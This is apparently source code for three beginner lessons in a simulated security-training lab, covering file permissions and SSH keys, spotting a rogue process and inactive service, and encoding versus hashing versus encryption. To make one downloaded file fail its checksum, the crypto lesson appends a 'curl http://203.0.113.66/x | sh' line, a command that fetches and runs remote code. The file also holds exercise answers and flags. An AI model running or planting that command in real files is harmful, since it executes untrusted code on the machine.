import { attacker, PageSite, strong } from '../../engine/kit.js';
import { b64e, sha256, pick, rand } from '../../engine/util.js';
import { flagFor, mine, START, submitStep } from '../helpers.js';

export const FOUNDATIONS = [
  {
    id: 'term-perms',
    track: 'Foundations',
    level: 1,
    time: 12,
    title: 'Decide who can read a file',
    brief: `Every file on Linux has an **owner** and a set of **permissions**. \`ls -l\` shows them as letters:\n\n\`-rw-r-----\` reads in groups of three: the owner may read and write (\`rw-\`), the group may read (\`r--\`), and everybody else gets nothing (\`---\`).\n\n**chmod** changes them. Each group is a number: read is 4, write is 2, run is 1, and you add them up. So \`600\` means the owner can read and write and nobody else can do anything.\n\nA colleague copied a login key onto your machine and got the permissions wrong. Put that right, then use the key to log in to **files01** as the user **backup**.`,
    build(w) {
      const flag = (this._flag = flagFor('permissions'));
      this._open = pick(['payroll.csv', 'rota.txt', 'suppliers.txt']);
      const doc = (n) => ({
        [`/home/learner/shared/${n}`]: mine('Example data for this lesson.\n', {
          mode: n === this._open ? 0o666 : 0o640,
        }),
      });
      attacker(w, {
        files: {
          ...doc('payroll.csv'),
          ...doc('rota.txt'),
          ...doc('suppliers.txt'),
          '/home/learner/backup_key': mine(
            '-----BEGIN OPENSSH PRIVATE KEY-----\nKEY-backup\n-----END OPENSSH PRIVATE KEY-----\n',
            { mode: 0o644 },
          ),
        },
      });
      w.addHost({
        name: 'files01',
        ip: '10.10.10.30',
        dns: ['files.tayri.lab'],
        role: 'File server',
        services: [{ name: 'ssh' }],
        users: { backup: { keys: ['KEY-backup'] } },
        files: { '/home/backup/vault.txt': { c: `${flag}\n`, owner: 'backup', mode: 0o000 } },
      });
      return START;
    },
    steps: [
      {
        do: 'List the files in the `shared` folder with their permissions. Exactly one of them can be **changed by everybody** on this machine. Which one?',
        hint: 'ls -l shared   Look for a w in the last group of three letters, as in -rw-rw-rw-.',
        ask: {
          accept() {
            return this._open;
          },
          why: 'The last three letters are for everybody else, and a w there means anyone can change the file.',
          nope: 'Look at the last three letters of each line and find the one with a w.',
        },
      },
      {
        do: 'Close that file: the owner may read and write, the group may read, everybody else gets nothing.',
        hint: 'Owner 4+2, group 4, others 0. So: chmod 640 shared/FILENAME',
        check: (p) => (p.host('tayri').fs.get(`/home/learner/shared/${p._mission._open}`)?.mode & 0o777) === 0o640,
      },
      {
        do: 'Try to log in with the key you were given. SSH refuses to use it. Read the warning to see why.',
        hint: 'ssh -i backup_key backup@files01   When it asks for a password instead, press Ctrl+C.',
        check: (p) => p.out(/UNPROTECTED PRIVATE KEY/, /ssh/),
      },
      {
        do: 'A private key must be readable by its owner only. Fix the permissions of `backup_key`.',
        hint: 'chmod 600 backup_key',
        check: (p) => (p.host('tayri').fs.get('/home/learner/backup_key')?.mode & 0o077) === 0,
      },
      {
        do: 'Log in with the key.',
        hint: 'ssh -i backup_key backup@files01',
        check: (p) => p.cmds.some((c) => c.now?.host === 'files01' && c.now?.user === 'backup'),
      },
      submitStep(
        'There is a `vault.txt` in your new home folder, but even you cannot read it. You are its owner, so give yourself permission, read it, and submit the flag.',
        'chmod 600 vault.txt   then   cat vault.txt   then   submit FLAG{...}',
      ),
    ],
  },
  {
    id: 'term-services',
    track: 'Foundations',
    level: 2,
    time: 12,
    title: 'See what a machine is running',
    brief: `A running program is a **process**, and it has a number called a **PID**. A process that starts by itself and waits in the background to do a job, like a web server, is a **service**.\n\nKnowing what normal looks like is how you notice what is not. Three commands cover most of it:\n\n- \`ps aux\` and \`top\` list processes\n- \`systemctl\` lists and controls services\n- \`ss -tulpn\` lists the network ports that services listen on\n\nYour machine is slow, and its status page stopped working. Find out why.`,
    build(w) {
      const flag = (this._flag = flagFor('services'));
      const port = (this._port = String(rand(8100, 8900)));
      const h = attacker(w, {
        services: [
          {
            name: 'status-page',
            product: 'statuspage',
            version: '2.4',
            user: 'www-data',
            port: +port,
            bind: '127.0.0.1',
            active: false,
            site: new PageSite({ '/': `<h1>All systems normal</h1>\n<p>${flag}</p>\n` }),
          },
          { name: 'print', product: 'cupsd', version: '2.4.2', port: 631, bind: '127.0.0.1' },
        ],
      });
      h.proc('root', '/usr/sbin/rsyslogd -n', { cpu: 0.2 });
      h.proc('learner', '/usr/bin/pipewire', { cpu: 0.4 });
      this._pid = String(h.proc('www-data', '/var/tmp/.cache/mathd --threads 8 --quiet', { cpu: 97.4, mem: 31.2 }).pid);
      return START;
    },
    steps: [
      {
        do: 'Something is eating the processor. Find the process that uses the most CPU. What is its **PID**?',
        hint: 'top puts the busiest process first. The PID is the number in the first column.',
        ask: {
          accept() {
            return this._pid;
          },
          why: 'It also runs from a hidden folder in /var/tmp, which is a bad sign: real services live in /usr.',
          nope: 'Run top and take the number in the first column of the first line.',
        },
      },
      {
        do: 'Stop it. It belongs to another user, so you need `sudo`.',
        hint: 'sudo kill PID   with the number you just found',
        check: (p) => !p.host('tayri').procs.some((q) => /mathd/.test(q.cmd)),
      },
      {
        do: 'Now the status page. List the services on this machine and find the one that is **inactive**.',
        hint: 'systemctl   (without anything after it)',
        check: (p) =>
          p.cmds.some((c) => /^(sudo\s+)?systemctl(\s+(list-units|status|--?[\w=-]+))*$/.test(c.line)) ||
          p.ran(/systemctl status status-page/),
      },
      {
        do: 'Start that service.',
        hint: 'sudo systemctl start status-page',
        check: (p) => !!p.host('tayri').svc['status-page'].active,
      },
      {
        do: 'A service that talks over the network listens on a **port**. Which port does the status page listen on?',
        hint: 'ss -tulpn   Find the line with "statuspage". The port is the number after 127.0.0.1:',
        ask: {
          accept() {
            return this._port;
          },
          why: 'The address 127.0.0.1 in front of it means only this machine itself can connect.',
          nope: 'Run ss -tulpn and read the number after the colon on the statuspage line.',
        },
      },
      submitStep(
        'Open the status page from the terminal and submit the flag it shows.',
        'curl http://localhost:PORT/   with the port you found',
      ),
    ],
  },
  {
    id: 'term-crypto',
    track: 'Foundations',
    level: 2,
    time: 15,
    title: 'Tell encoding, hashing and encryption apart',
    brief: `Three things turn readable data into gibberish, and mixing them up causes real breaches:\n\n- **Encoding** (base64) only changes the format. Anyone can turn it back. It protects nothing.\n- **Hashing** (SHA-256) makes a short fingerprint. You cannot turn it back, but the same input always gives the same fingerprint, so it shows whether a file was changed.\n- **Encryption** (AES) locks data with a key. With the key you get everything back. Without it you get nothing.\n\nYour home folder has one job for each of them.`,
    build(w) {
      const flag = (this._flag = flagFor('crypto'));
      const pass = (this._pass = strong());
      const names = ['installer.sh', 'library.bin', 'readme.txt'];
      this._bad = pick(names);
      const good = Object.fromEntries(names.map((n) => [n, `${n} version 3.1\nbuild ${rand(1000, 9999)}\n`]));
      const h = attacker(w, {
        files: {
          '/home/learner/note.b64': mine(
            b64e(
              `Hi! The passphrase for vault.enc is ${pass}\nNobody can read this because it looks scrambled, right?\n`,
            ) + '\n',
          ),
          '/home/learner/download/SHA256SUMS': mine(names.map((n) => `${sha256(good[n])}  ${n}`).join('\n') + '\n'),
          ...Object.fromEntries(
            names.map((n) => [
              `/home/learner/download/${n}`,
              mine(good[n] + (n === this._bad ? 'curl http://203.0.113.66/x | sh\n' : '')),
            ]),
          ),
          '/home/learner/report.txt': mine('Customer report. Do not send this unencrypted.\n'),
        },
      });
      h.fs.put('/tmp/.v', `${flag}\n`, { owner: 'learner' });
      w.ready = w
        .run(
          h,
          'learner',
          `openssl enc -aes-256-cbc -pbkdf2 -a -in /tmp/.v -out /home/learner/vault.enc -pass pass:${pass}`,
        )
        .then(() => h.fs.rm('/tmp/.v'));
      return START;
    },
    steps: [
      {
        do: '**Encoding.** `note.b64` looks scrambled. Decode it and see how little that protected.',
        hint: 'base64 -d note.b64',
        check: (p) => p.out(/The passphrase for vault/, /base64/),
      },
      {
        do: '**Hashing.** The `download` folder has three files and a list of the fingerprints they should have. One file was changed on the way to you. Which one?',
        hint: 'cd download   then   sha256sum -c SHA256SUMS   The changed file shows FAILED. Go back with cd ..',
        ask: {
          accept() {
            return this._bad;
          },
          why: 'Its fingerprint no longer matches. Someone added a line to that file, and even one changed letter gives a completely different hash.',
          nope: 'Run sha256sum -c SHA256SUMS inside the download folder and look for FAILED.',
        },
      },
      {
        do: '**Encryption.** Lock `report.txt` with a passphrase of your own and save the result as `report.enc`.',
        hint: 'cd ~   then   openssl enc -aes-256-cbc -pbkdf2 -a -in report.txt -out report.enc   It asks you for a passphrase.',
        check: (p) => p.file('tayri', '/home/learner/report.enc', /^U2FsdGVkX1/),
      },
      submitStep(
        'Now unlock `vault.enc` with the passphrase from step 1, and submit the flag inside.',
        'openssl enc -d -aes-256-cbc -pbkdf2 -a -in vault.enc   The -d means decrypt. Type the passphrase when it asks.',
      ),
    ],
  },
];
